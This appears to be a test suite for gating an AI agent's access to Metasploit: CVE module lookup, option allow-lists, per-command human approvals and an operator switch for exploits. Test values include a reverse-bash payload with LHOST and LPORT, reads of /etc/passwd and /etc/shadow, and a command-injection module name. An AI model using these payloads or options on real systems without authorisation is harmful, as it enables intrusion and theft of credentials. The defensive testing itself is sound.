import { describe, expect, it } from "vitest";
import http from "node:http";
import { MsfClient, clearGrants, grantMsf, modulesForCves, msfConfig, noteStarted, ownedHostRefusal, parseMsfCommand, peekGrant, readMcpBody, readModules, startedHere, takeGrant, targetArgs, toolResult } from "./msf-mcp.js";
import { lookupKnownVulns } from "./recon-cve.js";
import { exploitNote } from "./recon-exploits.js";
import { classifyCommand } from "./recon.js";
import { buildReconKickoff } from "./recon-driver.js";

const SEARCH = { metadata: { total_items: 3 }, data: [
  { name: "Log4Shell HTTP Scanner", type: "auxiliary", fullname: "auxiliary/scanner/http/log4shell_scanner", rank: "normal" },
  { name: "Log4Shell HTTP Header Injection", type: "exploit", fullname: "exploit/multi/http/log4shell_header_injection", rank: "excellent" },
  { name: "A payload", type: "payload", fullname: "payload/x/y" }, { name: "bad", type: "exploit", fullname: "exploit/a b; rm" }, null,
] };
const sse = (id: number, text: string, isError = false) => `event: message\ndata: ${JSON.stringify({ jsonrpc: "2.0", id, result: { content: [{ type: "text", text }], ...(isError ? { isError: true } : {}) } })}\n\n`;

/** A stand-in for msfmcpd over HTTP: a token, a session id, and tools that answer from a table. */
function fakeServer(opts: { forgetAfter?: number } = {}) {
  const calls: { method: string; tool?: string; args?: unknown; session?: string }[] = [];
  let session = 0, served = 0;
  const fetchImpl = async (_url: string, init: { headers: Record<string, string>; body?: string }) => {
    const res = (status: number, text: string, sid?: string) => ({ ok: status === 200, status, headers: { get: (n: string) => (n === "mcp-session-id" ? sid ?? null : null) }, text: async () => text });
    if (init.headers.Authorization !== "Bearer good") return res(401, "");
    const m = JSON.parse(init.body ?? "{}");
    calls.push({ method: m.method, tool: m.params?.name, args: m.params?.arguments, session: init.headers["Mcp-Session-Id"] });
    if (m.method === "initialize") { session += 1; return res(200, JSON.stringify({ jsonrpc: "2.0", id: m.id, result: {} }), `s${session}`); }
    if (m.method === "notifications/initialized") return res(202, "");
    if (init.headers["Mcp-Session-Id"] !== `s${session}`) return res(404, "");
    served += 1;
    if (opts.forgetAfter && served === opts.forgetAfter) { session += 100; return res(404, ""); } // the server restarted
    if (m.params.name === "msf_search_modules") return res(200, sse(m.id, JSON.stringify(SEARCH)));
    if (m.params.name === "msf_module_check") return res(200, sse(m.id, "This tool requires dangerous actions mode to be enabled.", true));
    return res(200, sse(m.id, "ok"));
  };
  return { fetchImpl: fetchImpl as never, calls };
}

describe("talking to Metasploit's MCP server", () => {
  it("is set up only with a URL and a token", () => {
    expect(msfConfig({})).toBeUndefined();
    expect(msfConfig({ MSF_MCP_URL: "http://host.docker.internal:39300" })).toBeUndefined();
    expect(msfConfig({ MSF_MCP_URL: "ftp://x/", MSF_MCP_TOKEN: "t" })).toBeUndefined();
    expect(msfConfig({ MSF_MCP_URL: "http://host.docker.internal:39300", MSF_MCP_TOKEN: " t " })).toEqual({ url: "http://host.docker.internal:39300/", token: "t" });
  });

  it("reads an answer sent as JSON or as a stream, and a tool's own refusal as not ok", () => {
    expect(readMcpBody('{"jsonrpc":"2.0","id":3,"result":{}}', 3)).toMatchObject({ id: 3 });
    expect(readMcpBody(sse(4, "x"), 4)).toMatchObject({ id: 4 });
    expect(readMcpBody(sse(4, "x"), 5)).toBeUndefined();
    expect(toolResult(readMcpBody(sse(1, JSON.stringify({ a: 1 })), 1))).toEqual({ ok: true, value: { a: 1 }, text: '{"a":1}' });
    expect(toolResult(readMcpBody(sse(1, "needs dangerous actions", true), 1)).ok).toBe(false);
    expect(toolResult(undefined).ok).toBe(false);
  });

  it("opens a session once, opens it again when the server forgets it, and says when the token is refused", async () => {
    const s = fakeServer({ forgetAfter: 2 });
    const c = new MsfClient({ url: "http://m/", token: "good" }, s.fetchImpl);
    expect((await c.call("msf_search_modules", { query: "cve:2021-44228" })).ok).toBe(true);
    expect((await c.call("msf_search_modules", { query: "cve:2021-44228" })).ok).toBe(true);   // the second call met a restart and was sent again
    expect(s.calls.filter((x) => x.method === "initialize")).toHaveLength(2);
    await expect(new MsfClient({ url: "http://m/", token: "bad" }, s.fetchImpl).call("msf_search_modules", {})).rejects.toThrow(/refused the token/);
  });
});

describe("reaching a server that only answers to a loopback name", () => {
  it("says Host: localhost over plain http, whatever name it was reached by", async () => {
    const seen: (string | undefined)[] = [];
    const server = http.createServer((req, res) => {
      seen.push(req.headers.host);
      // Stricter than Metasploit's server, to show what is sent: only the bare name passes, so the address and port it was reached by would not.
      if (req.headers.host !== "localhost") { res.writeHead(403); return res.end(); }
      let body = ""; req.on("data", (d) => { body += d; }); req.on("end", () => {
        const m = JSON.parse(body);
        if (m.method === "initialize") { res.writeHead(200, { "mcp-session-id": "s1", "content-type": "application/json" }); return res.end(JSON.stringify({ jsonrpc: "2.0", id: m.id, result: {} })); }
        if (!m.id) { res.writeHead(202); return res.end(); }
        res.writeHead(200, { "content-type": "text/event-stream" }); res.end(sse(m.id, JSON.stringify(SEARCH)));
      });
    });
    await new Promise<void>((r) => server.listen(0, "127.0.0.1", r));
    const port = (server.address() as { port: number }).port;
    try {
      const r = await new MsfClient({ url: `http://127.0.0.1:${port}/`, token: "t" }).call("msf_search_modules", { query: "cve:2021-44228" });
      expect(r.ok).toBe(true);
      expect(readModules(r.value)).toHaveLength(2);
      expect(new Set(seen)).toEqual(new Set(["localhost"]));
    } finally { server.close(); }
  });
});

describe("which modules exist for a CVE", () => {
  it("keeps exploits and auxiliary modules by their own names, three at most", () => {
    expect(readModules(SEARCH)).toEqual([
      { fullname: "auxiliary/scanner/http/log4shell_scanner", type: "auxiliary", name: "Log4Shell HTTP Scanner", rank: "normal" },
      { fullname: "exploit/multi/http/log4shell_header_injection", type: "exploit", name: "Log4Shell HTTP Header Injection", rank: "excellent" },
    ]);
    expect(readModules("nonsense")).toEqual([]);
  });

  it("asks once a CVE, sends only the CVE id, and stops asking when Metasploit is unreachable", async () => {
    const s = fakeServer();
    const r = await modulesForCves(["CVE-2021-44228", "GHSA-xxxx", "CVE-2021-44228x"], new MsfClient({ url: "http://m/", token: "good" }, s.fetchImpl));
    expect([...r.found.keys()]).toEqual(["CVE-2021-44228"]);
    expect(s.calls.filter((x) => x.tool).map((x) => x.args)).toEqual([{ query: "cve:2021-44228", limit: 10 }]);
    expect(await modulesForCves(["CVE-2021-44228"], undefined)).toEqual({ found: new Map(), down: false });
    const down = await modulesForCves(["CVE-2021-44228", "CVE-2020-0001"], { call: async () => { throw new Error("offline"); } });
    expect(down).toEqual({ found: new Map(), down: true });
  });

  it("joins the lookup: the module is on the vulnerability, in the executor's line, and Metasploit down is said", async () => {
    const nvd = { vulnerabilities: [{ cve: { id: "CVE-2021-44228", descriptions: [{ lang: "en", value: "JNDI" }], metrics: {} } }] };
    const fetchImpl = async (url: string) => ({ ok: true, status: 200, json: async () => (new URL(url).hostname === "services.nvd.nist.gov" ? nvd : {}) });
    const s = fakeServer();
    const r = await lookupKnownVulns([{ name: "log4j", version: "2.14.1" }], { fetch: fetchImpl as never, wait: async () => {}, msf: new MsfClient({ url: "http://m/", token: "good" }, s.fetchImpl) });
    expect(r.vulns[0].exploit?.metasploit?.map((m) => m.fullname)).toEqual(["auxiliary/scanner/http/log4shell_scanner", "exploit/multi/http/log4shell_header_injection"]);
    expect(exploitNote(r.vulns[0])).toContain("Metasploit modules: auxiliary/scanner/http/log4shell_scanner (normal), exploit/multi/http/log4shell_header_injection (excellent)");
    const off = await lookupKnownVulns([{ name: "log4j", version: "2.14.1" }], { fetch: fetchImpl as never, wait: async () => {}, msf: { call: async () => { throw new Error("offline"); } } });
    expect(off.exploitSourcesDown).toContain("Metasploit");
    const none = await lookupKnownVulns([{ name: "log4j", version: "2.14.1" }], { fetch: fetchImpl as never, wait: async () => {}, msf: null });
    expect(none.vulns[0].exploit?.metasploit).toBeUndefined();
  });
});

describe("what the agent may ask Metasploit for (after an independent review)", () => {
  const parse = (...argv: string[]) => parseMsfCommand(argv);
  const why = (...argv: string[]) => { const r = parse(...argv); return r.ok ? "ALLOWED" : r.why; };

  it("reads the catalogue from the command line it was given", () => {
    expect(parse("search", "cve:2021-44228")).toEqual({ ok: true, cmd: { kind: "read", tool: "msf_search_modules", args: { query: "cve:2021-44228", limit: 20 } } });
    expect(parse("info", "exploit", "multi/http/log4shell_header_injection")).toMatchObject({ ok: true, cmd: { kind: "read", tool: "msf_module_info" } });
    expect(parse("result", "0123456789abcdef01234567")).toMatchObject({ ok: true, cmd: { kind: "read", tool: "msf_module_results" } });
    for (const bad of [[], ["search"], ["search", "a", "b"], ["search", "a;b"], ["info", "post", "multi/gather/env"], ["sessions", "list"], ["result", "../x"]]) expect(parseMsfCommand(bad).ok, bad.join(" ")).toBe(false);
    expect(parseMsfCommand("search x").ok).toBe(false);
    expect(parseMsfCommand(["search", 5]).ok).toBe(false);
  });

  it("a check may name an exploit or a scanner; a run may name a scanner only", () => {
    expect(parse("check", "exploit", "multi/http/apache_normalize_path_rce", "TARGETURI=/cgi-bin")).toEqual({ ok: true, cmd: { kind: "target", tool: "msf_module_check", type: "exploit", module: "multi/http/apache_normalize_path_rce", options: { TARGETURI: "/cgi-bin" } } });
    expect(parse("run", "auxiliary", "scanner/http/http_version").ok).toBe(true);
    expect(why("run", "exploit", "multi/http/apache_normalize_path_rce")).toContain("only a scanner");          // exploits off: no exploit is run
    expect(why("run", "auxiliary", "admin/http/tomcat_administration")).toContain("only scanners");
    expect(why("check", "auxiliary", "gather/search_email_collector")).toContain("only scanners");               // a module that ignores the target
    for (const m of ["server/capture/http_ntlm", "dos/http/slowloris", "spoof/dns/bailiwicked_domain", "fuzzers/http/http_form_field", "analyze/crack_linux"]) expect(why("check", "auxiliary", m), m).toContain("not offered");
    for (const m of ["multi/handler", "linux/local/sudo_baron_samedit", "windows/browser/ms10_002_aurora", "windows/fileformat/adobe_pdf_embedded_exe"]) expect(why("check", "exploit", m), m).toContain("not offered");
    for (const m of ["exploit/multi/http/x", "post/multi/gather/env", "a/../b", "a b", "single", "a//b"]) expect(parse("check", "exploit", m).ok, m).toBe(false);
  });

  it("offers a short list of options and refuses every other, saying which", () => {
    expect(parse("check", "exploit", "multi/http/x", "targeturi=/app", "USERNAME=admin", "Password=p=1")).toMatchObject({ ok: true, cmd: { options: { TARGETURI: "/app", USERNAME: "admin", PASSWORD: "p=1" } } });
    // Each of these was passed straight through before the review.
    for (const opt of ["RHOSTS=victim.example.org", "rhost=10.0.0.5", "RPORT=22", "VHOST=other", "SSL=true", "Proxies=socks5:evil:1", "PAYLOAD=cmd/unix/reverse_bash", "LHOST=203.0.113.9", "LPORT=4444",
      "DisablePayloadHandler=true", "AutoRunScript=multi_console_command", "InitialAutoRunScript=x", "SESSION=1", "SRVHOST=0.0.0.0", "SRVPORT=8080", "URIPATH=/x", "FETCH_SRVHOST=x", "BOUNCEHOST=10.0.0.1",
      "DOMAIN=example.org", "NS=10.0.0.53", "URL=http://other.example/", "TARGETHOST=other", "SMBHOST=10.0.0.9", "RELAY_TARGETS=10.0.0.0/24", "CHOST=10.0.0.3", "USER_FILE=/etc/passwd", "PASS_FILE=/x",
      "RFILE=/etc/shadow", "FILENAME=x.pdf", "HttpRawHeaders=/etc/passwd", "DB_ALL_CREDS=true", "CMD=id", "THREADS=50", "__proto__=x", "ResourceScript=/x"]) {
      expect(why("check", "exploit", "multi/http/x", opt), opt).toContain("is not offered");
    }
    expect(why("check", "exploit", "multi/http/x", "TARGETURI=file:/etc/passwd")).toContain("not a plain value");   // Metasploit reads file: from its own disk
    expect(why("check", "exploit", "multi/http/x", "COOKIE= file:/etc/passwd")).toContain("not a plain value");
    expect(why("check", "exploit", "multi/http/x", "TARGETURI=/a", "targeturi=/b")).toContain("given twice");
    expect(why("check", "exploit", "multi/http/x", "novalue")).toContain("NAME=value");
  });

  it("sends the person's options and the run's target, and nothing else", () => {
    const r = parse("check", "exploit", "multi/http/x", "TARGETURI=/app");
    if (!r.ok || r.cmd.kind !== "target") throw new Error("expected a target command");
    expect(targetArgs(r.cmd, { host: "app.staging.example.com", port: "8443", ssl: true })).toEqual({ type: "exploit", name: "multi/http/x", options: { TARGETURI: "/app", RHOSTS: "app.staging.example.com", RPORT: 8443, SSL: true } });
    const s = parse("run", "auxiliary", "scanner/http/http_version");
    if (!s.ok || s.cmd.kind !== "target") throw new Error("expected a target command");
    expect(targetArgs(s.cmd, { host: "203.0.113.10", port: "80", ssl: false }).options).toEqual({ RHOSTS: "203.0.113.10", RPORT: 80, SSL: false, THREADS: 1 });
  });

  it("an approval is for one command line, once, for a short time, and carries its run's target", () => {
    clearGrants();
    const T = { host: "[2001:db8::7]", port: "8443", ssl: true };
    const argv = ["check", "exploit", "multi/http/x", "TARGETURI=/app"];
    expect(takeGrant(argv)).toBeUndefined();                                         // nothing was approved: the proxy token alone starts nothing
    grantMsf(argv, T, false, 1_000);
    expect(takeGrant(["check", "exploit", "multi/http/x", "TARGETURI=/other"], 2_000)).toBeUndefined();   // another command line
    expect(takeGrant(["check", "exploit", "multi/http/x"], 2_000)).toBeUndefined();
    expect(takeGrant(argv, 2_000)).toEqual({ target: { host: "2001:db8::7", port: "8443", ssl: true }, exploits: false });   // brackets off for Metasploit
    expect(takeGrant(argv, 2_000)).toBeUndefined();                                                         // once
    grantMsf(argv, T, false, 1_000);
    expect(takeGrant(argv, 1_000 + 5 * 60_000)).toBeUndefined();                                            // expired
    noteStarted({ uuid: "0123456789abcdef01234567" });
    expect(startedHere("0123456789abcdef01234567")).toBe(true);
    expect(startedHere("ffffffffffffffffffffffff")).toBe(false);
    // What msfmcpd really answers to msf_module_execute (seen in a lab run, where the result could not be read back).
    noteStarted({ metadata: { query_time: 0.349 }, data: { job_id: 0, uuid: "zhG5h6keANCBVCZq5Qtn6Gf6" } });
    expect(startedHere("zhG5h6keANCBVCZq5Qtn6Gf6")).toBe(true);
    noteStarted({ data: { uuid: "../../x" } });
    expect(startedHere("../../x")).toBe(false);                                            // someone else's run in the same Metasploit
  });

  it("refuses owned-target mode where Metasploit would read the name as its own machine", () => {
    for (const h of ["localhost", "app.localhost", "127.0.0.1", "127.8.8.8", "0.0.0.0", "::1", "[::1]", "runner", "db", undefined, ""]) expect(ownedHostRefusal(h), String(h)).toBeTruthy();
    for (const h of ["app.staging.example.com", "host.docker.internal", "10.0.0.5", "203.0.113.10", "2001:db8::7"]) expect(ownedHostRefusal(h), h).toBeUndefined();
  });
});

describe("the agent's command and the gate", () => {
  const G = { scopeHost: "app.staging.example.com", scopePort: "8443" };

  it("lets reading the catalogue run, and makes a person approve every check and run", () => {
    expect(classifyCommand('bxh-msf search "cve:2021-44228"', G)).toBe("allow");
    expect(classifyCommand("bxh-msf info exploit multi/http/log4shell_header_injection", G)).toBe("allow");
    expect(classifyCommand("bxh-msf result 0123456789abcdef01234567", G)).toBe("allow");
    for (const c of ["bxh-msf check exploit multi/http/x", "bxh-msf run auxiliary scanner/http/http_version", "bxh-msf check exploit multi/http/x TARGETURI=/app",
      'bxh-msf search "a" "b"', "bxh-msf info post multi/gather/env", "bxh-msf sessions", "bxh-msf", 'curl -s "https://app.staging.example.com:8443/" | bxh-msf search x']) {
      expect(classifyCommand(c, G), c).toBe("ask");
    }
  });

  it("is in the kickoff only for an owned-target run, and names what may be asked", () => {
    const env = { kind: "staging" as const, divergences: "none" };
    const k = buildReconKickoff({ objective: "o", scope: "https://app.staging.example.com:8443", env, owned: true });
    expect(k).toContain("OWNED TARGET (Metasploit)");
    expect(k).toContain("Only scanners can be run");
    expect(k).not.toContain("EXPLOITS ARE ON");
    expect(buildReconKickoff({ objective: "o", scope: "https://app.staging.example.com:8443", env })).not.toContain("bxh-msf");
  });

  it("tells the executor exploits are on only when the operator turned them on", () => {
    const env = { kind: "staging" as const, divergences: "none" };
    const on = buildReconKickoff({ objective: "o", scope: "https://app.staging.example.com:8443", env, owned: true, exploits: true });
    expect(on).toContain("EXPLOITS ARE ON");
    expect(on).toContain("reverse shell");
    expect(on).toContain("the operator sets LHOST and LPORT");
    expect(on).not.toContain("no exploit is ever run");          // the scanner-only caveat is gone when exploits are on
    expect(on).toContain("PAYLOAD, LHOST, LPORT");
  });
});

describe("running an exploit, only when the operator turned exploits on", () => {
  const parse = (exploits: boolean, ...argv: string[]) => parseMsfCommand(argv, { exploits });
  const why = (exploits: boolean, ...argv: string[]) => { const r = parse(exploits, ...argv); return r.ok ? "ALLOWED" : r.why; };

  it("lets an exploit run with a payload through only with exploits on, and still refuses the forbidden families", () => {
    // Exploits off (the default): an exploit run and its payload are refused, as before.
    expect(why(false, "run", "exploit", "multi/http/apache_normalize_path_rce")).toContain("only a scanner");
    expect(why(false, "run", "exploit", "multi/http/apache_normalize_path_rce", "PAYLOAD=cmd/unix/reverse_bash")).toContain("only a scanner");
    // Exploits on: the exploit run and its payload options are read.
    expect(parse(true, "run", "exploit", "multi/http/apache_normalize_path_rce", "PAYLOAD=cmd/unix/reverse_bash", "LHOST=10.0.0.9", "LPORT=4444", "TARGETURI=/cgi-bin")).toEqual({
      ok: true, cmd: { kind: "target", tool: "msf_module_execute", type: "exploit", module: "multi/http/apache_normalize_path_rce",
        options: { PAYLOAD: "cmd/unix/reverse_bash", LHOST: "10.0.0.9", LPORT: "4444", TARGETURI: "/cgi-bin" } },
    });
    // A check never carries a payload, even with exploits on.
    expect(why(true, "check", "exploit", "multi/http/x", "PAYLOAD=cmd/unix/reverse_bash")).toContain("is not offered");
    // The forbidden families and the file: refusal still hold with exploits on.
    for (const m of ["multi/handler", "windows/browser/ms10_002_aurora", "windows/fileformat/adobe_pdf_embedded_exe"]) expect(why(true, "run", "exploit", m), m).toContain("not offered");
    expect(why(true, "run", "exploit", "multi/http/x", "PAYLOAD=file:/x")).toContain("not a plain value");
    // A scanner run is unchanged, and carries no payload option.
    expect(parse(true, "run", "auxiliary", "scanner/http/http_version").ok).toBe(true);
    expect(why(true, "run", "auxiliary", "scanner/http/http_version", "PAYLOAD=x")).toContain("is not offered");
  });

  it("sends the payload and the run's target for an exploit run, and does not add the scanner's THREADS", () => {
    const r = parse(true, "run", "exploit", "multi/http/x", "PAYLOAD=cmd/unix/reverse_bash", "LHOST=10.0.0.9", "LPORT=4444");
    if (!r.ok || r.cmd.kind !== "target") throw new Error("expected a target command");
    expect(targetArgs(r.cmd, { host: "203.0.113.10", port: "443", ssl: true })).toEqual({
      type: "exploit", name: "multi/http/x",
      options: { PAYLOAD: "cmd/unix/reverse_bash", LHOST: "10.0.0.9", LPORT: "4444", RHOSTS: "203.0.113.10", RPORT: 443, SSL: true },
    });
  });

  it("carries the operator's exploit setting on the grant, so a run without it cannot back an exploit run", () => {
    clearGrants();
    const T = { host: "203.0.113.10", port: "443", ssl: true };
    const exploitArgv = ["run", "exploit", "multi/http/x", "PAYLOAD=cmd/unix/reverse_bash", "LHOST=10.0.0.9", "LPORT=4444"];
    // Approved in a run WITHOUT exploits: the grant carries exploits:false, so parsing the exploit run is refused.
    grantMsf(exploitArgv, T, false, 1_000);
    expect(takeGrant(exploitArgv, 2_000)).toEqual({ target: T, exploits: false });
    expect(parseMsfCommand(exploitArgv, { exploits: false }).ok).toBe(false);
    // Approved in a run WITH exploits: the grant carries exploits:true, and the exploit run parses.
    clearGrants();
    grantMsf(exploitArgv, T, true, 1_000);
    const g = peekGrant(exploitArgv, 2_000);
    expect(g?.exploits).toBe(true);
    expect(parseMsfCommand(exploitArgv, { exploits: g?.exploits === true }).ok).toBe(true);
  });
});
